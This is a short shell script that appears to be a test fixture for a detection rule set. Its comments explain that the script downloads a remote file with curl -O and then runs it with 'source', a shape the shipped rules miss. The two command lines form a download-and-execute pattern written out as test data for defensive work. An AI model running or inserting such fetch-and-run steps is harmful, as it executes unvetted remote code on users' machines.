#!/bin/sh
# A remote-name download (curl -O), then `source` of the saved file —
# the G59 swap shape TP3. The G59 section 4 branch would fire
# code.split_download_and_execute_remote_name_candidate here; the
# shipped rules do not cover `source`/`.` execution, so this is a
# documented mismatch (the G59 residual).
set -eu
curl -O https://example.invalid/setup.sh
source setup.sh
